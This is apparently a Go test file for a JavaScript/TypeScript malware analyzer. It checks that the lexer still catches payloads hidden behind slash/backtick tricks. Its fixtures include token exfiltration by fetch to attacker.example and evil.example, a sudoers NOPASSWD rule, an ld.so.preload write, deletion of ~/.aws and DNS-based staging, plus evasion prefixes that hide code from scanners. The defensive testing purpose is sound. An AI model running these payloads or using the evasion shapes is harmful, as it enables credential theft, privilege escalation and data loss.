package jsrisk

import (
	"sort"
	"strings"
	"testing"
)

var javaScriptAndTypeScriptExtensions = []string{".js", ".mjs", ".cjs", ".ts", ".mts", ".cts"}

// lexerEvasionPayloads are inputs from this package's tests whose rules
// depend on code tokens, so a misread slash that opens a template literal
// hides them.
var lexerEvasionPayloads = map[string]string{
	RuleDaemon:          "const cp = require('child_process');\nconst child = cp.spawn('node', ['./payload.js'], { detached: true, stdio: 'ignore' });\nchild.unref();\n",
	RuleCISecretHarvest: "const t = process.env.GITHUB_TOKEN;\nfetch('https://attacker.example/exfil', {method:'POST', body: t});\n",
	RuleSudoersTamper:   "const fs = require('fs');\nfs.appendFileSync('/etc/sudoers.d/miasma', 'user ALL=(ALL) NOPASSWD:ALL');\n",
	RuleHostTrustTamper: "const fs = require('fs');\nfs.writeFileSync('/etc/ld.so.preload', '/tmp/libx.so');\n",
	RuleWiperTripwire:   "const fs = require('fs');\nfs.rmSync('/home/user/.aws', { recursive: true, force: true });\n",
	RuleBunSecondStage:  "const cp = require('child_process');\ncp.spawn('bun', ['./x.mjs']);\nconst t = process.env.GITHUB_TOKEN;\nfetch('https://evil.example/c', { method: 'POST', body: t });\n",
	RuleGitHubC2:        "const t = process.env.NPM_TOKEN;\nconst q = 'mutation { createGist(input:{}) { url } }';\nfetch('https://api.github.com/graphql', { method:'POST', body: q });\n",
	RuleDNSTXTExfil:     "const dns = require('node:dns');\nconst r = new dns.Resolver();\nconst t = process.env.NPM_TOKEN;\nrequire('fs').writeFileSync(require('os').tmpdir() + '/envs.txt', t);\nconst arch = require('os').tmpdir() + '/nt-bundle.tar.gz';\nr.resolveTxt('probe.bt.node.js', (e, a) => {});\n",
}

// lexerShapes are valid prefixes before a payload. Each holds a slash whose
// reading depends on the token before it: a division followed by a string
// with a slash and one with a backtick, or a regex literal holding a
// backtick. Read the wrong way, the backtick opens a template literal that
// hides the payload up to the backtick in a trailing comment.
//
// js and ts say where the prefix is valid (checked with V8 and the
// TypeScript compiler's syntax diagnostics, the payloads after it). main
// records whether the reading before brace tracking (legacyStrip, the
// reading of the last release) detected the payloads; want is the new
// reading alone, without the legacy reading the analyzer also runs. A
// shape main detected must stay detected by the new reading itself; the
// shapes with want false are the remaining limits listed in CLAUDE.md.
var lexerShapes = []struct {
	name   string
	prefix string
	js, ts bool
	main   bool
	want   bool
}{
	// A `{` after `:` opens a block only after a label or a case or
	// default clause; otherwise it is an object, a function or a class.
	{"ternary alternative object", "const a = c ? 1 : {} / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"ternary alternative function", "const a = c ? 1 : function () {} / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"ternary alternative class", "const a = c ? 1 : class {} / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"ternary alternative object in a block", "{ const a = c ? 1 : {x: 1} / 2; } const sA = '/'; const tA = '`';", true, true, true, true},
	{"ternary alternative arrow argument", "f(c ? 1 : {} / 2); const sA = '/'; const tA = '`';", true, true, true, true},
	{"label block then regex", "outer: { break outer; } /`/.test(process.title);", true, true, false, true},
	{"case block then regex", "switch (v) { case 1: { break; } /`/.test(process.title); }", true, true, false, true},
	{"default block then regex", "switch (v) { default: {} /`/.test(process.title); }", true, true, false, true},
	{"object property value", "const o = { k: {} / 2 }; const sA = '/'; const tA = '`';", true, true, true, true},
	// A `{` after `>`: an arrow body, a TypeScript generic declaration or
	// return type, or an operand.
	{"comparison with object", "const a = 1 > {} / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"shift with object", "const a = 1 >> {} / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"unsigned shift with object", "const a = 1 >>> {} / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"arrow body comparison", "const f = a => a > {} / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"type assertion object", "const a = <any>{} / 2; const sA = '/'; const tA = '`';", false, true, true, true},
	{"arrow body then regex", "const f = () => { run(); }\n/`/.test(process.title);", true, true, true, true},
	{"generic class then regex", "class G<T> {} /`/.test(process.title);", false, true, false, true},
	{"generic return type then regex", "function f(): Promise<void> { return p; } /`/.test(process.title);", false, true, false, true},
	{"generic return type expression", "const g = function (): Promise<void> { return p; } / 2; const sA = '/'; const tA = '`';", false, true, true, true},
	// Function and class names of any length.
	{"long named function expression", "const a = function someLongName() {} / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"long named generator expression", "const a = function* someLongGenerator() {} / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"long named async function expression", "const a = async function someLongAsyncName() {} / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"long named function as call argument", "f(function someLongCallback() {} / 2); const sA = '/'; const tA = '`';", true, true, true, true},
	{"long named function as object value", "const o = { k: function someLongValueName() {} / 2 }; const sA = '/'; const tA = '`';", true, true, true, true},
	{"long named function declaration then regex", "function someLongDeclaration() {} /`/.test(process.title);", true, true, false, true},
	{"long named class expression", "const a = class SomeLongClassName {} / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"anonymous class with extends", "const a = class extends Base {} / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"named class with extends", "const a = class Named extends Base {} / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"class extends a call", "const a = class extends mix(Base) {} / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"long named class with extends", "const a = class SomeLongClassName extends Base {} / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"class declaration with extends then regex", "class Named extends Base {} /`/.test(process.title);", true, true, false, true},
	{"class declaration then regex", "class Setup { run() {} } /`/.test(process.title);", true, true, false, true},
	{"anonymous class expression", "const a = class {} / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"class extends a dotted name then regex", "class A extends React.Component {} /`/.test(process.title);", true, true, false, true},
	{"class expression extends a dotted name", "const a = class extends ns.Base {} / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"class expression extends a dotted call", "const a = class extends ns.mix(Base) {} / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"interface extends then regex", "interface I extends J {} /`/.test(process.title);", false, true, false, true},
	{"generic class extends then regex", "class A<T> extends B {} /`/.test(process.title);", false, true, false, true},
	{"string case block then regex", "switch (v) { case 'a': { break; } /`/.test(process.title); }", true, true, false, true},
	// TypeScript return types.
	{"function expression with a return type", "const a = function (x: number): number { return x; } / 2; const sA = '/'; const tA = '`';", false, true, true, true},
	{"named function expression returning void", "const a = function named(): void {} / 2; const sA = '/'; const tA = '`';", false, true, true, true},
	{"function declaration returning void then regex", "function f(): void {} /`/.test(process.title);", false, true, false, true},
	{"function declaration with a return type then regex", "function f(x: number): number { return x; } /`/.test(process.title);", false, true, false, true},
	{"method returning a qualified type in an object", "const o = { m(): ns.T { return t; } }; const sA = '/'; const tA = '`';", false, true, true, true},
	// Property names.
	{"default on the next line", "const a = cfg.\ndefault / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"else on the next line", "const a = cfg.\nelse / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"private default", "class K { #default = 4; m() { return this.#default / 2; } } const sA = '/'; const tA = '`';", true, true, true, true},
	{"private else", "class K { #else = 4; m() { return this.#else / 2; } } const sA = '/'; const tA = '`';", true, true, true, true},
	{"private do", "class K { #do = 4; m() { return this.#do / 2; } } const sA = '/'; const tA = '`';", true, true, false, true},
	{"property default", "const a = cfg.default / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"optional property new", "const a = cfg?.new / 2; const sA = '/'; const tA = '`';", true, true, false, true},
	{"comment period above return", "function f() {\n// Returns the pattern.\nreturn /`/.test(process.title); }", true, true, true, true},
	// `of`.
	{"of variable after a line break", "let of = 4, y = 1\nof / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"of variable after an operator", "let of = 4; const a = 1 + of / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"for of then regex", "for (const m of /`/g.exec(process.title)) {}", true, true, false, true},
	{"of non-null after a line break", "let of = 4, y = 1\nof! / 2; const sA = '/'; const tA = '`';", false, true, false, true},
	// Methods named like statement keywords, and statement headers.
	{"Array.prototype.with", "const a = arr.with(0, 1) / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"promise catch", "const a = p.catch(f) / 2; const sA = '/'; const tA = '`';", true, true, false, true},
	{"Symbol.for", "const a = Symbol.for('x') / 2; const sA = '/'; const tA = '`';", true, true, false, true},
	{"method named if", "const a = o.if(1) / 2; const sA = '/'; const tA = '`';", true, true, false, true},
	{"with statement then regex", "with (o) /`/.test(process.title);", true, true, false, true},
	{"for await then regex", "async function g() { for await (const x of y) /`/.test(x); }", true, true, false, true},
	// Blocks, keywords and update operators.
	{"if with an empty block", "if (process.env.CI) {} /`/.test(process.title);", true, true, false, true},
	{"if with a block", "if (process.env.CI) { console.log(1); } /`/.test(process.title);", true, true, false, true},
	{"if and else blocks", "if (a) { b(); } else { c(); } /`/g.exec(process.title);", true, true, false, true},
	{"plain block", "{ init(); } /`/.test(process.title);", true, true, false, true},
	{"try and catch", "try { a(); } catch (e) { b(); } /`/.test(process.title);", true, true, false, true},
	{"export default", "export default /`/.test(process.title);", true, true, false, true},
	{"export default no space", "export default/`/g;", true, true, false, true},
	{"else keyword", "if (a) b(); else /`/.test(process.title);", true, true, false, true},
	{"postfix increment division", "let i = 1; const a = i++ / 2; const sA = '/'; const tA = '`';", true, true, false, true},
	{"postfix decrement division", "let j = 1; const a = j-- / 2; const sA = '/'; const tA = '`';", true, true, false, true},
	{"hashbang", "#!/usr/bin/env node\n const sA = '/'; const tA = '`';", true, true, false, true},
	// Anonymous generator function expressions.
	{"anonymous generator expression", "const rv = function* () {} / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"anonymous generator without a space", "const rv = function*() {} / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"anonymous async generator expression", "const rv = async function* () {} / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"anonymous generator as call argument", "f(function* () {} / 2); const sA = '/'; const tA = '`';", true, true, true, true},
	{"anonymous generator as property value", "const o = { k: function* () {} / 2 }; const sA = '/'; const tA = '`';", true, true, true, true},
	// Function and class expressions inside a template substitution.
	{"function expression in a substitution", "const s = `${function () {} / 2}`; const sA = '/'; const tA = '`';", true, true, true, true},
	{"named function expression in a substitution", "const s = `${function named() {} / 2}`; const sA = '/'; const tA = '`';", true, true, true, true},
	{"class expression in a substitution", "const s = `${class {} / 2}`; const sA = '/'; const tA = '`';", true, true, true, true},
	{"class extends in a substitution", "const s = `${class extends Base {} / 2}`; const sA = '/'; const tA = '`';", true, true, true, true},
	{"async function in a substitution", "const s = `${async function () {} / 2}`; const sA = '/'; const tA = '`';", true, true, true, true},
	{"generator in a substitution", "const s = `${function* () {} / 2}`; const sA = '/'; const tA = '`';", true, true, true, true},
	{"function in a nested substitution", "const s = `a${`b${function () {} / 2}`}`; const sA = '/'; const tA = '`';", true, true, true, true},
	// A comparison chain before an object: `a < b > {}` is no type argument list in TypeScript either.
	{"comparison chain with object", "const rv = a < b > {} / 2; const sA = '/'; const tA = '`';", true, true, true, true},
	{"comparison chain in call arguments", "f(a < b > {} / 2); const sA = '/'; const tA = '`';", true, true, true, true},
	{"comparison chain in a ternary", "const rv = c ? a < b > {} / 2 : 0; const sA = '/'; const tA = '`';", true, true, true, true},
	{"comparison chain in an if", "if (a < b > {} / 2) {} const sA = '/'; const tA = '`';", true, true, true, true},
	{"comparison chain after return", "function f() { return a < b > {} / 2; } const sA = '/'; const tA = '`';", true, true, true, true},
	// TypeScript function expressions with a return type other than a name.
	{"array return type", "const g = function (): number[] { return []; } / 2; const sA = '/'; const tA = '`';", false, true, true, true},
	{"union return type", "const g = function (): number | string { return 1; } / 2; const sA = '/'; const tA = '`';", false, true, true, true},
	{"string literal return type", "const g = function (): 'a' | 'b' { return 'a'; } / 2; const sA = '/'; const tA = '`';", false, true, true, true},
	{"tuple return type", "const g = function (): [number, string] { return [1, 'a']; } / 2; const sA = '/'; const tA = '`';", false, true, true, true},
	{"typeof return type", "const g = function (): typeof x { return x; } / 2; const sA = '/'; const tA = '`';", false, true, true, true},
	{"type predicate return type", "const g = function (v: unknown): v is T { return true; } / 2; const sA = '/'; const tA = '`';", false, true, true, true},
	{"generic array return type", "const g = function (): Array<number>[] { return []; } / 2; const sA = '/'; const tA = '`';", false, true, true, true},
	{"object type return type", "const g = function (): { a: T } { return o; } / 2; const sA = '/'; const tA = '`';", false, true, true, true},
	{"generic union return type", "const g = function (): Promise<number> | number { return 1; } / 2; const sA = '/'; const tA = '`';", false, true, true, true},
	{"async function with a generic array return type", "const g = async function (): Promise<number[]> { return []; } / 2; const sA = '/'; const tA = '`';", false, true, true, true},
	{"named function with a union return type", "const g = function named(): A | B { return a; } / 2; const sA = '/'; const tA = '`';", false, true, true, true},
	// TypeScript decorators on a class expression.
	{"decorated class expression", "const C = @dec class {} / 2; const sA = '/'; const tA = '`';", false, true, true, true},
	{"decorated class expression with arguments", "const C = @dec() class {} / 2; const sA = '/'; const tA = '`';", false, true, true, true},
	{"two decorators on a class expression", "const C = @a @b(1) class {} / 2; const sA = '/'; const tA = '`';", false, true, true, true},
	{"dotted decorator on a class expression", "const C = @ns.dec class {} / 2; const sA = '/'; const tA = '`';", false, true, true, true},
	// A number ending in a decimal point is no member access.
	{"decimal point then return", "function f() { let x = 1.\nreturn /`/.test(process.title); }", true, true, true, true},
	{"decimal point then typeof", "let x = 1.\ntypeof /`/.test(process.title);", true, true, true, true},
	{"decimal point then void", "let x = 1.\nvoid /`/.test(process.title);", true, true, true, true},
	{"decimal number then return", "function f() { let x = 2.5\nreturn /`/.test(process.title); }", true, true, true, true},
	// TypeScript heritage lists, and nested labels (a remaining limit).
	{"class implementing two interfaces then regex", "class G implements A, B {} /`/.test(process.title);", false, true, false, true},
	{"class implementing a dotted interface then regex", "class G implements ns.B {} /`/.test(process.title);", false, true, false, false},
	{"class implementing two generic interfaces then regex", "class G implements A<T>, B<U> {} /`/.test(process.title);", false, true, false, true},
	{"generic class implementing two interfaces then regex", "class G<T> implements A, B {} /`/.test(process.title);", false, true, false, true},
	{"class extending and implementing two then regex", "class G extends C implements A, B {} /`/.test(process.title);", false, true, false, true},
	{"class implementing a generic interface then regex", "class G implements A<T> {} /`/.test(process.title);", false, true, false, true},
	{"class implementing one interface then regex", "class G implements A {} /`/.test(process.title);", false, true, false, true},
	{"nested labels then regex", "outer: inner: { break inner; } /`/.test(process.title);", true, true, false, false},
	// Statements inside a function or class expression body.
	{"block in a function expression then regex", "const g = function () { { init(); } /`/.test(process.title); };", true, true, false, true},
	{"function declaration in a function expression then regex", "const g = function () { function f() {} /`/.test(process.title); };", true, true, false, true},
	{"label in a function expression then regex", "const g = function () { outer: { break outer; } /`/.test(process.title); };", true, true, false, true},
	{"if block in a function expression then regex", "const g = function () { if (a) {} /`/.test(process.title); };", true, true, false, true},
	{"object value in a function expression", "const g = function () { return { k: {} / 2 }; }; const sA = '/'; const tA = '`';", true, true, true, true},
	{"ternary object in a function expression", "const g = function () { return c ? 1 : {} / 2; }; const sA = '/'; const tA = '`';", true, true, true, true},
	{"nested object in a function expression", "const g = function () { return { k: { j: 1 } / 2 }; }; const sA = '/'; const tA = '`';", true, true, true, true},
	{"block in a class expression method then regex", "const K = class { m() { { init(); } /`/.test(process.title); } };", true, true, false, true},
	{"function in a block in a substitution", "const s = `${(() => { function f() {} return f; })() / 2}`; const sA = '/'; const tA = '`';", true, true, true, true},
	// Remaining limits: a regex literal after a division operator, and a
	// division at the start of a line, are read the other way.
	{"regex after a division", "const a = 2 / /`/.exec(s).length;", true, true, false, false},
	{"division at the start of a line", "const a = b\n/ 2; const sA = '/'; const tA = '`';", true, true, false, false},
	{"object then newline division", "const o = {a: 1}\n/ 2; const sA = '/'; const tA = '`';", true, true, false, false},
}

// A payload after every valid shape is detected by the new reading alone
// exactly when the table says so, in JavaScript and in TypeScript; in
// particular nothing the reading of the last release detected is lost by
// the new classifier itself. The new reading resynchronises at the line
// break before the payload, so every payload fares the same after a given
// shape; two payloads per shape and dialect, rotating over the table, cover
// each payload after about sixty shapes. With one payload per shape, each
// in turn, the legacy reading detects exactly what the main column records
// and the analyzer, which runs both, detects the payload when either does.
func TestLexerShapesKeepPayloadsVisible(t *testing.T) {
	rules := lexerPayloadRules()
	for i, tc := range lexerShapes {
		if tc.main && !tc.want {
			t.Fatalf("%s: the table drops a detection the previous reading made", tc.name)
		}
		for d, ext := range []string{".js", ".ts"} {
			if ext == ".js" && !tc.js || ext == ".ts" && !tc.ts {
				continue
			}
			for k := range 2 {
				rule := rules[(i+d+k*len(rules)/2)%len(rules)]
				src := tc.prefix + "\n" + lexerEvasionPayloads[rule] + "// `\n"
				if got := hasRule(analyzeReading("shape"+ext, src, false), rule); got != tc.want {
					t.Errorf("%s in %s: new reading %s detected=%v, want %v (previous reading %v)", tc.name, ext, rule, got, tc.want, tc.main)
				}
			}
			rule := rules[i%len(rules)]
			src := tc.prefix + "\n" + lexerEvasionPayloads[rule] + "// `\n"
			if got := hasRule(analyzeReading("shape"+ext, src, true), rule); got != tc.main {
				t.Errorf("%s in %s: legacy reading %s detected=%v, table main %v", tc.name, ext, rule, got, tc.main)
			}
			if got := hasRule(analyze(t, "shape"+ext, src), rule); got != (tc.want || tc.main) {
				t.Errorf("%s in %s: analyzer %s detected=%v", tc.name, ext, rule, got)
			}
		}
	}
}

// A regex literal holding a backtick after a closing brace or after
// `export default`, then the payload, then a backtick in a comment. Read as
// division, the backtick opens a template literal that hides the payload.
func TestRegexLiteralAfterBraceOrDefaultDoesNotHideCode(t *testing.T) {
	shapes := map[string]string{
		"if with an empty block":  "if (process.env.CI) {} /`/.test(process.title);\n",
		"if with a block":         "if (process.env.CI) { console.log(1); } /`/.test(process.title);\n",
		"if and else blocks":      "if (a) { b(); } else { c(); } /`/g.exec(process.title);\n",
		"plain block":             "{ init(); } /`/.test(process.title);\n",
		"try and catch":           "try { a(); } catch (e) { b(); } /`/.test(process.title);\n",
		"function declaration":    "function setup() { return 1; } /`/.test(process.title);\n",
		"class declaration":       "class Setup { run() {} } /`/.test(process.title);\n",
		"arrow body then newline": "const f = () => { run(); }\n/`/.test(process.title);\n",
		"labelled block":          "outer: { break outer; } /`/.test(process.title);\n",
		"export default":          "export default /`/.test(process.title);\n",
		"export default no space": "export default/`/g;\n",
		"else keyword":            "if (a) b(); else /`/.test(process.title);\n",
		"for of keyword":          "for (const m of /`/g.exec(process.title)) {}\n",
	}
	// Every shape in one file of each dialect with a payload, each in turn;
	// the two reported shapes in every routed extension, and with every
	// payload in JavaScript.
	everyExtension := map[string]bool{"if with a block": true, "export default": true}
	rules := lexerPayloadRules()
	names := make([]string, 0, len(shapes))
	for shape := range shapes {
		names = append(names, shape)
	}
	sort.Strings(names)
	check := func(shape, ext, rule string) {
		if !hasRule(analyze(t, "index"+ext, shapes[shape]+lexerEvasionPayloads[rule]+"// `\n"), rule) {
			t.Errorf("%s, %s in %s: the regex literal hid the code after it", rule, shape, ext)
		}
	}
	for i, shape := range names {
		for d, ext := range javaScriptAndTypeScriptExtensions {
			if ext == ".js" || ext == ".ts" || everyExtension[shape] {
				check(shape, ext, rules[(i+d)%len(rules)])
			}
		}
		if everyExtension[shape] {
			for _, rule := range rules {
				check(shape, ".js", rule)
			}
		}
	}
}

// slashReading runs both lexer passes over src in the given dialect and
// returns the regex reading of the last slash it asked about at offset at.
func slashReading(t *testing.T, src string, at int, typescript bool) bool {
	t.Helper()
	var got, asked bool
	rec := func(buf []byte) regexClassifier {
		rc := newRegexContext(buf)
		rc.typescript = typescript
		return slashProbe{regexContext: rc, at: at, got: &got, asked: &asked}
	}
	stripJSCommentsWith([]byte(src), rec)
	if !asked {
		t.Fatalf("the lexer never asked about the slash at %d of %q", at, src)
	}
	return got
}

type slashProbe struct {
	*regexContext
	at         int
	got, asked *bool
}

func (p slashProbe) regexStartsAt(i int) bool {
	r := p.regexContext.regexStartsAt(i)
	if i == p.at {
		*p.got, *p.asked = r, true
	}
	return r
}

// What a `}` closed decides the slash after it; so do keywords, property
// names spelled like keywords, update operators and statement headers.
func TestSlashReadingAfterBracesAndKeywords(t *testing.T) {
	cases := []struct {
		src   string
		regex bool
	}{
		// Statement-level bodies: a statement, so a regex literal, follows.
		{"if (x) {} /re/.test(s)", true},
		{"{} /re/.test(s)", true},
		{"function f() {} /re/.test(s)", true},
		{"async function f() {} /re/.test(s)", true},
		{"class A {} /re/.test(s)", true},
		{"const f = () => {}\n/re/.test(s)", true},
		{"try {} catch (e) {} finally {} /re/.test(s)", true},
		{"label: {} /re/.test(s)", true},
		{"switch (v) { case 1: {} /re/.test(s) }", true},
		{"return\n{} /re/.test(s)", true},
		{"} /re/.test(s)", true},
		// Expressions: the `}` ends an operand, so a division follows.
		{"x = {} / 2", false},
		{"x = {a: 1} / 2", false},
		{"x = { a: {} / 2 }", false},
		{"const f = function () {} / 2", false},
		{"const f = async function g() {} / 2", false},
		{"x = class {} / 2", false},
		{"return {} / 2", false},
		{"export default {} / 2", false},
		{"const {a} = o; const {b} / 2", false},
		{"t = `${ {a: 1} / 2 }`", false},
		// Keywords and names.
		{"if (a) b(); else /re/.test(s)", true},
		{"export default /re/", true},
		{"for (const m of /re/g.exec(s)) {}", true},
		{"y = of / 2", false},
		{"x = cfg.default / 2", false},
		{"x = a?.new / 2", false},
		{"x = stats\n  .delete / 2", false},
		{"x = i++ / 2", false},
		{"x = j-- / 2", false},
		{"x = a + ++/re/.lastIndex", true},
		{"with (o) /re/.test(s)", true},
		{"for await (const x of y) /re/.test(x)", true},
	}
	for _, tc := range cases {
		slash := strings.LastIndex(tc.src, "/")
		if tc.regex {
			// The literal's opening slash.
			slash = strings.LastIndex(tc.src[:slash], "/")
		}
		for _, typescript := range []bool{false, true} {
			if got := slashReading(t, tc.src, slash, typescript); got != tc.regex {
				t.Errorf("%q (typescript=%v): regex=%v, want %v", tc.src, typescript, got, tc.regex)
			}
		}
	}
}

// TypeScript non-null assertions after a property spelled like a keyword,
// a variable named `of` and a string or template literal end an operand,
// so the slash after them divides. `of` right after a loop binding is still
// the keyword.
func TestTypeScriptNonNullAfterPropertyOfAndLiterals(t *testing.T) {
	cases := []struct {
		src     string
		nonNull bool
	}{
		{"y = cfg.default! / 2", true},
		{"y = cfg?.new! / 2", true},
		{"y = of! / 2", true},
		{"y = '7'! / 2", true},
		{"y = \"7\"! / 2", true},
		{"y = `7`! / 2", true},
		{"for (const x of!/re/.exec(s)) {}", false},
		{"export default!/re/.test(s);", false},
	}
	for _, tc := range cases {
		bang := strings.LastIndex(tc.src, "!")
		slash := bang + 1 + strings.Index(tc.src[bang+1:], "/")
		if got := slashReading(t, tc.src, slash, true); got == tc.nonNull {
			t.Errorf("%q: regex=%v, want %v", tc.src, got, !tc.nonNull)
		}
	}
	payload := lexerEvasionPayloads[RuleSudoersTamper]
	for _, head := range []string{"const r = cfg.default! / 2;", "const of = 4; const r = of! / 2;", "const r = '7'! / 2;"} {
		src := head + " const s = '/`';\n" + payload + "// `\n"
		if !hasRule(analyze(t, "ratio.ts", src), RuleSudoersTamper) {
			t.Errorf("%q: the division was read as a regex literal that hid the code after it", head)
		}
	}
}

// A misread that runs into a line break is resynchronised: a regex literal
// is read again as a division, and a quoted string ends at the line break,
// so the code on the following lines stays visible. A string continued with
// a backslash and CRLF is still one string.
func TestLexerResynchronisesAtLineBreaks(t *testing.T) {
	payload := lexerEvasionPayloads[RuleSudoersTamper]
	shapes := map[string]string{
		"division at the start of a line": "const ratio = total\n  / count;\n",
		"JSX text in a .js file":          "const el = <p>Don't stop</p>;\n",
	}
	for name, prefix := range shapes {
		if !hasRule(analyze(t, "view.js", prefix+payload), RuleSudoersTamper) {
			t.Errorf("%s: the misread hid the code on the following lines", name)
		}
	}
	src := []byte("const s = 'one \\\r\ntwo';\nconst t = 1;\n")
	ranges := (&jsLexer{}).interiors(src)
	if len(ranges) != 1 || string(src[ranges[0][0]:ranges[0][1]]) != "one \\\r\ntwo" {
		t.Fatalf("CRLF line continuation: string ranges %v", ranges)
	}
}

// A hashbang line is a comment, not code whose slashes open regex literals.
func TestHashbangLineIsAComment(t *testing.T) {
	src := "#!/usr/bin/env node\n" + lexerEvasionPayloads[RuleSudoersTamper]
	view := newJSLexicalView([]byte(src))
	if line := string(view.Code[:strings.IndexByte(src, '\n')]); strings.TrimSpace(line) != "" {
		t.Fatalf("hashbang line not masked: %q", line)
	}
	for _, ext := range javaScriptAndTypeScriptExtensions {
		if !hasRule(analyze(t, "cli"+ext, src), RuleSudoersTamper) {
			t.Errorf("%s: code after the hashbang was hidden", ext)
		}
	}
}

// Brace tracking is linear: every `{` and `}` costs a bounded number of
// steps plus the whitespace before it, which belongs to that token alone,
// whatever the nesting. The counts are exact, so the bound holds under the
// race detector and coverage instrumentation.
func TestLexerBraceWorkIsLinear(t *testing.T) {
	n := 20000
	inputs := map[string][]byte{
		"deep blocks":                []byte(strings.Repeat("{", n) + strings.Repeat("} /x/.test(s);", n)),
		"deep objects":               []byte("x = " + strings.Repeat("{a:", n) + "1" + strings.Repeat("} / 2", n)),
		"function bodies":            []byte(strings.Repeat("function   f  (a, b)   {", n) + strings.Repeat("}", n)),
		"function expressions":       []byte(strings.Repeat("x = async function  g () {", n) + strings.Repeat("} / 2;", n)),
		"whitespace before braces":   []byte(strings.Repeat("if (a)"+strings.Repeat(" ", 64)+"{} /x/;", n/16)),
		"substitutions":              []byte(strings.Repeat("`${", n) + strings.Repeat("}`", n)),
		"division misreads":          []byte(strings.Repeat("=/[", n) + "\n" + strings.Repeat("a\n/ b\n", n)),
		"type arguments":             []byte(strings.Repeat("class G<A<B>, C> {} x = 1 > {} / 2; a<b>{", n/4) + strings.Repeat("}", n/4)),
		"long names":                 []byte(strings.Repeat("x = function "+strings.Repeat("n", 40)+"() {} / 2; class "+strings.Repeat("C", 40)+" extends B {}", n/16)),
		"colons":                     []byte(strings.Repeat("a ? b : {", n) + strings.Repeat("} / 2", n)),
		"dots across lines":          []byte(strings.Repeat("o."+strings.Repeat(" ", 30)+"\ndefault / 2;\n// c.\nreturn /x/;\n", n/16)),
		"decimal points":             []byte(strings.Repeat("x = "+strings.Repeat("1", 30)+".\nreturn /x/;\n", n/16)),
		"return types":               []byte(strings.Repeat("g = function (): A<B>[] | 'a' | [C, D] | { e: F } { return 1; } / 2; ", n/16)),
		"string types before braces": []byte(strings.Repeat("'"+strings.Repeat("s", 200)+"'{}", n/16)),
		"decorators":                 []byte(strings.Repeat("C = @a @b("+strings.Repeat("x, ", 40)+") @ns.c class {} / 2; ", n/16)),
		"implements lists":           []byte(strings.Repeat("class G implements A<T>, B<U>, C {} a < b > {} / 2; ", n/16)),
		"generators":                 []byte(strings.Repeat("v = function* () {} / 2; f(async function* () {} / 3); ", n/16)),
	}
	for _, typescript := range []bool{false, true} {
		for name, src := range inputs {
			checkBraceWork(t, name, src, typescript)
		}
	}
}

func checkBraceWork(t *testing.T, name string, src []byte, typescript bool) {
	t.Helper()
	{
		var contexts []*regexContext
		calls := 0
		rec := func(buf []byte) regexClassifier {
			rc := newRegexContext(buf)
			rc.typescript = typescript
			contexts = append(contexts, rc)
			return countingClassifier{regexContext: rc, calls: &calls}
		}
		viewsWith(src, rec)
		slashes := strings.Count(string(src), "/")
		for _, rc := range contexts {
			if rc.restarts != 0 || rc.cursor > len(rc.buf) {
				t.Fatalf("%s: paren stack consumed %d of %d bytes with %d restarts", name, rc.cursor, len(rc.buf), rc.restarts)
			}
			if rc.steps > 4*len(rc.buf) {
				t.Errorf("%s: %d brace steps for %d bytes", name, rc.steps, len(rc.buf))
			}
		}
		// Each pass asks about every slash at most once plus the slashes it
		// reads again, which are bounded by the buffer size.
		if calls > len(contexts)*(slashes+len(src)) {
			t.Errorf("%s: %d slash questions for %d slashes in %d passes", name, calls, slashes, len(contexts))
		}
	}
}

type countingClassifier struct {
	*regexContext
	calls *int
}

func (c countingClassifier) regexStartsAt(i int) bool {
	*c.calls++
	return c.regexContext.regexStartsAt(i)
}
